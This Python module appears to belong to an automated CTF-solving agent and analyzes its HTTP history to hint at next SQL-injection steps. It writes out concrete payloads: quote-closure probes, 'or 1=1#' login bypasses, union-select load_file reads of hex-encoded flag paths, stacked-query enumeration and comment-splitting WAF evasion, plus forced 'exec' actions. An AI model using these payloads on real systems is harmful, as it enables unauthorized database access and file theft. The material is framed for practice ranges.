"""sql-injection 技能的分析器：引号闭合符推断（正向） + 引号枚举（负向）。

放在技能目录而不是 ``utils/facts.py`` 的原因：
- 事实板是通用组件，只收集"响应指纹/基线/停滞"这类客观数据；
- "引号上下文、union 回显"是 SQL 注入专属语义，属于本技能；
- 改技能/加题型时只改本目录，不动 Agent 主循环。

两条产出：
1. **正向（sink-context）**：出现"非基线的 union 响应"时，取该 payload 的闭合符，
   告诉模型"可用双引号/单引号"，避免换上下文前继续用错的引号。
2. **负向（quote-enum）**：当"单引号注入 payload 多次全部回到基线、且从未试过双引号"时，
   主动提示先试双引号。这条不绑定任何具体题目：任何"单引号失败"的 SQL 题都适用，
   避免模型过早下"参数没进 SQL"的结论。
"""

from __future__ import annotations

import re
from typing import Any, Dict, List

UNION_RE = re.compile(r"(?i)(ununionion|union\s+select)")
# 注入结构信号：union/select/from/1,2,3/报错函数/0x/CHAR/CONCAT 等。
# 只要 body 含这些就说明是“注入尝试”，不是“最小闭合符对照”。
STRUCTURE_RE = re.compile(
    r"(?i)(union|select|from|where|1\s*[=,]\s*[12]|sleep\s*\(|extractvalue|updatexml|floor|gtid|exp\s*\(|"
    r"load_file|0x[0-9a-f]{2,}|char\s*\(|concat|count\s*\(|group by|报错|--|%23|\s#)")
INJECT_MARKER_RE = re.compile(
    r"(?i)(sleep\s*\(|union|oorr|1\s*=\s*1|%23|--\s*-| and | or )")
# 把不含黑名单词的函数名也双写，会变成不存在的函数名（load_file -> looad_file / loaad_file -> 500）。
OVERWRITE_RE = re.compile(r"(?i)loo+ad_file|loa{2,}d_file|lload_file")
# secure_file_priv 限定的可读目录（如 /var/lib/mysql-files/）
SECURE_DIR_RE = re.compile(
    r"secure_file_priv[^/\n]*?(/[\w./-]+?)</|/[\w./-]*mysql-files[\w./-]*/",
    re.IGNORECASE)
QUOTES = "\"'"


def _fingerprint(item: Dict[str, Any]) -> str | None:
    metadata = (item.get("tool_result") or {}).get("metadata") or {}
    sha = metadata.get("body_sha256")
    if not sha:
        return None
    return f"{str(sha)[:12]}/{metadata.get('status')}/{metadata.get('body_bytes_read')}"


def _status(fingerprint: str) -> int:
    try:
        return int(fingerprint.split("/")[1])
    except (IndexError, ValueError):
        return 0


def _baseline_failure(responses: Dict[str, Any]) -> str | None:
    """“失败页基线” = 非 500 中出现次数最多的指纹。

    不能把 500 错误当成基线：500 是 SQL 报错，不是稳定失败页；
    否则单引号 payload 返回的“失败页”会被误判成非基线（假阳性）。
    """
    candidates = {sig: entry for sig, entry in responses.items() if _status(sig) != 500}
    if not candidates:
        return None
    return max(candidates.items(), key=lambda kv: kv[1]["count"])[0]


_COMMENT_RE = re.compile(r"/\*.*?\*/", re.DOTALL)


def _observation_text(item: Dict[str, Any]) -> str:
    tr = item.get("tool_result")
    if isinstance(tr, dict):
        return str(tr.get("output") or "") or str(item.get("observation") or "")
    return str(item.get("observation") or "")


def _decoded_body(item: Dict[str, Any]) -> str:
    """取 http_request 的注入载体：POST 看 body，GET 看 url 的 query 部分。

    归一化：URL 解码 + 去掉内联注释（``/**/`` 在 MySQL 里当空格），
    否则 ``uni/**/on sel/**/ect`` 这类绕过写法匹配不到 union/select。
    """
    ai = item.get("action_input") or {}
    raw = str(ai.get("body") or ai.get("url") or "")
    raw = raw.replace("%22", '"').replace("%27", "'")
    return _COMMENT_RE.sub(" ", raw)


def _is_multipart(body: str) -> bool:
    return body.lstrip().startswith("--")


def _quote_context_note(history: List[Dict[str, Any]], baseline: str,
                        responses: Dict[str, Any]) -> List[Dict[str, Any]]:
    """正向：找到可用闭合符（union 返回了“非失败页”的 2xx/3xx 响应）。"""
    for item in history or []:
        if item.get("action") != "http_request" or item.get("observation") is None:
            continue
        body = _decoded_body(item)
        match = UNION_RE.search(body)
        if not match or _is_multipart(body):
            continue
        fingerprint = _fingerprint(item)
        # 只有“真正成功/全新页面”才算：不是 500、不是失败页基线、也不是反复出现的固定页
        # （WAF 拦截页常是 200 且非基线，但会重复出现 —— 计数>=2 的是固定页，不是成功回显）。
        repeating = (responses.get(fingerprint) or {}).get("count", 0) >= 2
        if not fingerprint or _status(fingerprint) == 500 or fingerprint == baseline or repeating:
            continue
        window = body[max(0, match.start() - 60):match.start()]
        quotes = [char for char in window if char in QUOTES]
        if not quotes:
            continue
        quote = quotes[-1]
        name = '双引号 "' if quote == '"' else "单引号 '"
        other = "单引号" if quote == '"' else "双引号"
        return [{
            "id": "sink-context",
            "text": (f"[注入上下文] 可用闭合符：{name}"
                     f"（step {item.get('step')} 的 union 响应为非失败页 {fingerprint}）；"
                     f"{other}的 payload 都回到失败页，换上下文之前不要再用它闭合。"),
            "data": {"quote": quote, "step": item.get("step"),
                     "signature": fingerprint, "baseline": baseline},
        }]
    return []


def _quote_enum_note(history: List[Dict[str, Any]], baseline: str) -> List[Dict[str, Any]]:
    """负向：单引号多次失败且从未试过双引号 ⇒ 先试双引号（通用，不限题目）。"""
    single_tries = 0
    single_steps: List[int] = []
    double_tried = False
    for item in history or []:
        if item.get("action") != "http_request" or item.get("observation") is None:
            continue
        body = _decoded_body(item)
        if _is_multipart(body):
            continue
        if not INJECT_MARKER_RE.search(body):
            continue
        fingerprint = _fingerprint(item)
        has_single = "'" in body
        has_double = '"' in body
        failed = fingerprint == baseline or (fingerprint and _status(fingerprint) == 500)
        if has_single and not has_double and failed:
            single_tries += 1
            single_steps.append(item.get("step"))
        if has_double:
            double_tried = True

    if single_tries >= 3 and not double_tried:
        steps = ",".join(str(s) for s in single_steps[:5])
        return [{
            "id": "quote-enum",
            "text": (
                f"[注入上下文·负向] 已用单引号尝试 {single_tries} 次（step {steps}）且全部回到基线，"
                "而从未试过双引号。请**先依次试双引号闭合**（%22=双引号）："
                "`username=admin%22%23`、`admin%22%20and%20sleep(3)%23`、"
                "`admin%22%20oorr%201%3D1%23`，再考虑“参数没进 SQL”。"
            ),
            "data": {"single_quote_failures": single_tries, "steps": single_steps},
        }]
    return []


def _overwrite_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """负向：把不含黑名单词的函数名也双写（load_file -> looad_file/loaad_file 等）会变成错误函数名→500。"""
    spellings: List[str] = []
    steps: List[int] = []
    for item in (history or []):
        if item.get("observation") is None:
            continue
        match = OVERWRITE_RE.search(_decoded_body(item))
        if match:
            if match.group(0).lower() not in spellings:
                spellings.append(match.group(0).lower())
            steps.append(item.get("step"))
    if not spellings:
        return []
    first = ",".join(str(s) for s in steps[:5])
    kinds = "/".join(spellings[:3])
    return [{
        "id": "load-file-overwrite",
        "text": (
            f"[load_file] 检测到对 load_file 的过度双写（{kinds}，step {first}）：load_file 不含黑名单词，"
            "不需要双写；这样会变成**不存在的函数名**，MySQL 会报错 500。请改用 `load_file`，"
            "路径里的 flag 等被删词用 0x hex：/var/lib/mysql-files/flag → 0x2f7661722f6c69622f6d7973716c2d66696c65732f666c6167。"
        ),
        "data": {"steps": steps, "spellings": spellings},
    }]


def _secure_dir_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """当观察到 secure_file_priv 限定目录时，主动提示去读该目录下的 flag。

    通用触发：任何 SQL 靶场只要通过 union 回显出 `@@secure_file_priv` 的目录，
    就说明 load_file 只能读那个目录 —— flag 文件常常就放在那里，且要用 hex 绕开
    WAF 对 "flag" 词的删除。
    """
    for item in (history or []):
        if item.get("observation") is None:
            continue
        tr = item.get("tool_result")
        text = (tr.get("output") if isinstance(tr, dict) else "") or str(item.get("observation") or "")
        if "secure_file_priv" not in text and "mysql-files" not in text:
            continue
        match = SECURE_DIR_RE.search(text)
        if not match:
            continue
        directory = match.group(0).rstrip("/")
        if not directory.startswith("/"):
            continue
        flag_hex = (directory + "/flag").encode().hex()
        flagtxt_hex = (directory + "/flag.txt").encode().hex()
        return [{
            "id": "secure-dir-load",
            "text": (
                f"[load_file] secure_file_priv 限定可读目录 {directory}/，而 load_file 只能读该目录。"
                f"flag 文件很可能就放在这里，请先试：\n"
                f"  `union select 1,load_file(0x{flag_hex}),3#`   （读 {directory}/flag）\n"
                f"  `union select 1,load_file(0x{flagtxt_hex}),3#`  （读 {directory}/flag.txt）\n"
                f"路径里的 flag 用 hex 是因为它会被 WAF 删词。若两者都返回 NULL，再回头处理登录判定。"
            ),
            "data": {"secure_dir": directory + "/",
                     "flag_hex": flag_hex, "flagtxt_hex": flagtxt_hex},
        }]
    return []


def _static_entry_note(history: List[Dict[str, Any]], responses: Dict[str, Any]) -> List[Dict[str, Any]]:
    """负向：大量注入 payload 全部返回同一静态页 ⇒ 入口不对，先读 form action 找真实端点。

    小模型常犯：对着静态首页的 ?id=/username= 一通注入，全返回同一页面还在继续。
    只要 http_request 达到一定数量且响应指纹高度重复（≤2 种非 500），就提示去读
    首页 HTML 的 form action / 字段，把请求打到真实处理端点。
    """
    requests = [it for it in (history or []) if it.get("action") == "http_request"
                and it.get("observation") is not None]
    if len(requests) < 4:
        return []
    sigs = [f for f in (_fingerprint(it) for it in requests) if f]
    distinct = set(sigs)
    non_500 = {f for f in distinct if _status(f) != 500}
    # 只有“所有 payload 都打到同一个页面”才判定为静态入口；
    # 若已出现第二种非 500 页面（如 union 成功回显），则不是入口问题。
    if len(non_500) != 1 or len(sigs) < 4:
        return []
    return [{
        "id": "static-entry",
        "text": (
            f"[入口] {len(requests)} 次 http_request 全部返回同一页面（{sorted(non_500)}），"
            "说明这不是真实处理端点或注入点不在这里。请先用 run_command/curl 抓首页完整 HTML，"
            "找到 `<form action=\"...\">` 与字段名，把请求打到真实端点（如 check.php/login.php），"
            "不要继续对当前 URL 注入。"
        ),
        "data": {"request_count": len(requests), "signatures": sorted(distinct)},
    }]


def _minimal_oracle_note(history: List[Dict[str, Any]], baseline: str,
                         responses: Dict[str, Any]) -> List[Dict[str, Any]]:
    """负向：已经发了一堆复杂 union/报错 payload 全失败，却从未做过"最小闭合符对照"。

    小模型常跳步：直接上 union/注释拆分/报错函数，从没发一条只含引号的 payload
    （如 ``admin'``）去确认"到底单引号会不会产生 500/错误回显页"。那条最小对照
    才是建立 oracle 的起点，也才能确定注入点与闭合符。
    """
    if not history:
        return []
    is_minimal = False
    for it in history or []:
        if it.get("action") != "http_request" or it.get("observation") is None:
            continue
        body = _decoded_body(it)
        if '"' not in body and "'" not in body:
            continue
        if not STRUCTURE_RE.search(body):
            is_minimal = True
            break
    if is_minimal:
        return []
    # 有没有 ≥3 个带引号且含注入结构、却全部失败/拦截的 payload
    heavy_fails = 0
    for it in history or []:
        if it.get("action") != "http_request" or it.get("observation") is None:
            continue
        body = _decoded_body(it)
        if ("'" not in body and '"' not in body) or not STRUCTURE_RE.search(body):
            continue
        fp = _fingerprint(it)
        repeating = (responses.get(fp) or {}).get("count", 0) >= 2 if fp else False
        if fp and (_status(fp) == 500 or fp == baseline or repeating):
            heavy_fails += 1
    if heavy_fails < 3:
        return []
    return [{
        "id": "minimal-oracle",
        "text": (
            f"[oracle] 已对注入点发了 {heavy_fails} 个复杂 payload（union/报错/注释拆分）但都失败或拦截，"
            "且从未做过最小闭合符对照。请先各发一条**只含闭合符**的 payload 确定 oracle 与闭合符：\n"
            "  `username=admin'&password=x`  和  `username=admin\"&password=x`\n"
            "看单引号/双引号是否产生 500 或**错误信息回显页**（有回显 → 走报错注入；无回显 → 布尔/时间盲注）。"
            "不要继续直接发 union/报错组合。"
        ),
        "data": {"heavy_fail_count": heavy_fails},
    }]


LOGIN_FORM_RE = re.compile(r"(?i)<form[^>]*action=[\"']?([\w./-]+\.php)")
# 命令注入式 body（跑偏到 target=/cat 等）
_CMD_DRIFT_RE = re.compile(r"(?i)(target=|;id|;cat|\$IFS|cat\s+.*flag)")
# 从页面提取 demo 账号提示（如 Username: demo, Password: demo）
_DEMO_CREDS_RE = re.compile(
    r"(?i)(?:username|user)[:：]\s*([^\s<,;]+).*?(?:password|pass)[:：]\s*([^\s<,;]+)")


def _extract_demo_creds(history: List[Dict[str, Any]]) -> tuple[str, str] | None:
    for it in history or []:
        text = str((it.get("tool_result") or {}).get("output") or "") + " " + str(it.get("observation") or "")
        m = _DEMO_CREDS_RE.search(text)
        if m and "demo" in (m.group(1) + m.group(2)).lower():
            return m.group(1), m.group(2)
    return None


def _login_endpoint_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """登录表单 SQL 注入：真实端点是 form action（如 check.php），别打根路径/跑偏命令注入。

    SQL 场景专属（放在本技能），给出恒真 `or 1=1#` 起点。
    若表单是 JWT 登录（action=/token 或页面含 demo 账号/access_token），改提示"POST 凭据拿 JWT"并产出 exec。
    """
    form_action = None
    for it in history or []:
        if it.get("observation") is None:
            continue
        text = _observation_text(it)
        # 先试 .php action；再试任意路径 action（JWT /token 等）
        m = LOGIN_FORM_RE.search(text) or re.search(r"<form[^>]*action\s*=\s*[\"']?([\w./-]+)", text, re.I)
        if m:
            form_action = m.group(1)
            break
    if not form_action:
        return []
    # JWT 登录：action=/token 或页面有 demo 账号/access_token 提示
    if "/token" in form_action or any(("demo" in str((it.get("tool_result") or {}).get("output") or "").lower()
                                       or "access_token" in str((it.get("tool_result") or {}).get("output") or "").lower()
                                       or "login for access token" in str((it.get("tool_result") or {}).get("output") or "").lower())
                                      for it in (history or []) if it.get("observation") is not None):
        demo = _extract_demo_creds(history)  # (user, pass) 或 None
        u, p = demo if demo else ("demo", "demo")
        return [{
            "id": "jwt-login-endpoint",
            "text": (
                f"[登录] 页面是 JWT 登录，真实端点是 `<form action=\"{form_action}\">`（POST 表单）。"
                f"先 POST `{form_action}` 表单（`username={u}&password={p}`）拿 JWT/token，再带 "
                "`Authorization: Bearer` 探索受保护端点（/company/{id}/jobs、/edit_profile/{id}）。"
                "不要打 `?cmd=` 或 GET /token。"
            ),
            "data": {
                "form_action": form_action,
                "exec": {"action": "http_request", "method": "POST", "path": "/" + form_action.lstrip("/"),
                         "body": f"username={u}&password={p}",
                         "headers": {"Content-Type": "application/x-www-form-urlencoded"}},
            },
        }]
    # 已 Login Success（泄漏口令哈希）→ 交给"爆破哈希"知识，不再重复提示 or 1=1#。
    success = any("Login Success" in str((it.get("tool_result") or {}).get("output") or "")
                  for it in (history or []))
    if success:
        return []
    # 只要登录表单上出现过注入尝试（端点可能已对也可能在根路径），且未成功，就提示恒真起点。
    injecting = False
    for it in (history or [])[-8:]:
        if it.get("action") != "http_request":
            continue
        payload = _decoded_body(it)  # 同时看 POST body 和 GET 的 URL query
        if UNION_RE.search(payload) or INJECT_MARKER_RE.search(payload) or _CMD_DRIFT_RE.search(payload):
            injecting = True
            break
    if not injecting:
        return []
    return [{
        "id": "login-endpoint",
        "text": (
            f"[注入端点] 页面是登录表单，真实 SQL 注入端点是 `<form action=\"{form_action}\">`。"
            f"先把载荷打进 `username` 参数：GET `{form_action}?username=' or 1=1#&password=x`（恒真，"
            "黑名单可 `/**/or/**/1=1#`）；登录成功再按需提取/爆破口令哈希。"
            "不要打在根路径 body，也不要跑偏去命令注入。"
        ),
        "data": {
            "form_action": form_action,
            "exec": {"action": "http_request", "method": "GET",
                     "path": "/" + form_action.lstrip("/"), "body": "username=' or 1=1#&password=x"},
        },
    }]


def _form_param_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """GET 表单且无 action（提交到当前页）→ 参数名来自 <input name="X">，注入到 ?X=。

    覆盖 easy_sql 这类 `<form method="get"><input name="inject">` 的注入点发现；
    与登录表单(action=*.php) 互补，参数不在固定端点而是当前页 query。
    """
    GET_FORM_RE = re.compile(r"(?i)<form[^>]*method\s*=\s*[\"']get[\"']")
    INPUT_RE = re.compile(r"<input[^>]*name\s*=\s*[\"']([^\"']+)[\"']")
    for it in history or []:
        if it.get("observation") is None:
            continue
        text = _observation_text(it)
        if not GET_FORM_RE.search(text):
            continue
        if re.search(r"<form[^>]*action\s*=", text, re.I):  # 有 action 走 login-endpoint
            continue
        m = INPUT_RE.search(text)
        if m:
            name = m.group(1)
            return [{
                "id": "form-param",
                "text": (
                    f"[注入端点] 页面表单是 GET 且无 action（提交到当前页），SQL 注入参数是 `<input name=\"{name}\">`，"
                    f"即 URL 的 `?{name}=`。请把闭合符/payload 打进 `?{name}=`（如 `?{name}=1'`、`?{name}=1' or 1=1#`），"
                    "先做布尔对照（and 1=1 / and 1=2 响应不同）确认注入点。"
                ),
                "data": {
                    "param": name,
                    # 框架在模型卡死时强制执行的确定性动作（http_request 会做 URL 编码）
                    "exec": {"action": "http_request", "method": "GET",
                             "path": "/", "body": f"{name}=1' or 1=1#&password=x"},
                },
            }]
    return []


def _pregmatch_select_filter_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """观察里出现 `preg_match("/select|.../i")` 过滤器回显 ⇒ 明确告知 select 被封。

    覆盖 preg_match（黑名单正则拦截）与 str_ireplace（替换）不同：
    preg_match 时 **union/double-write/注释拆分全部无效**，唯一出路是堆叠 `;show tables;` 枚举 + boolean blind。
    """
    FILTER_RE = re.compile(r"(?i)preg_match\(\s*[\"']/select\|")
    for it in history or []:
        if it.get("observation") is None:
            continue
        text = _observation_text(it)
        if not FILTER_RE.search(text):
            continue
        return [{
            "id": "pregmatch-select-blocked",
            "text": (
                "[过滤] 观察显示后端用 `preg_match(\"/select|update|delete|drop|insert|where|.\\/i\")` 过滤，"
                "**union select / 双写 / sel/**/ect 注释拆分全部无效**（preg_match 不是 str_ireplace）。"
                "请改用：1) 堆叠查询枚举 `1'; show tables;#` / `1'; show databases;#`；"
                "2) `describe <表>` 看列；3) 提数据用 boolean blind（and/or）或 load_file。别再发 union select。"
            ),
        }]
    return []


def analyze(history: List[Dict[str, Any]], facts: Dict[str, Any]) -> List[Dict[str, Any]]:
    responses = facts.get("responses") or {}
    baseline = _baseline_failure(responses)
    notes: List[Dict[str, Any]] = _secure_dir_note(list(history or []))
    notes.extend(_login_endpoint_note(list(history or [])))
    notes.extend(_form_param_note(list(history or [])))
    notes.extend(_pregmatch_select_filter_note(list(history or [])))
    notes.extend(_static_entry_note(list(history or []), responses))
    if baseline is None:
        return notes + _overwrite_note(list(history or []))

    positive = _quote_context_note(list(history or []), baseline, responses)
    if positive:
        notes.extend(positive)
    else:
        notes.extend(_quote_enum_note(list(history or []), baseline))
        notes.extend(_minimal_oracle_note(list(history or []), baseline, responses))
    notes.extend(_overwrite_note(list(history or [])))
    return notes
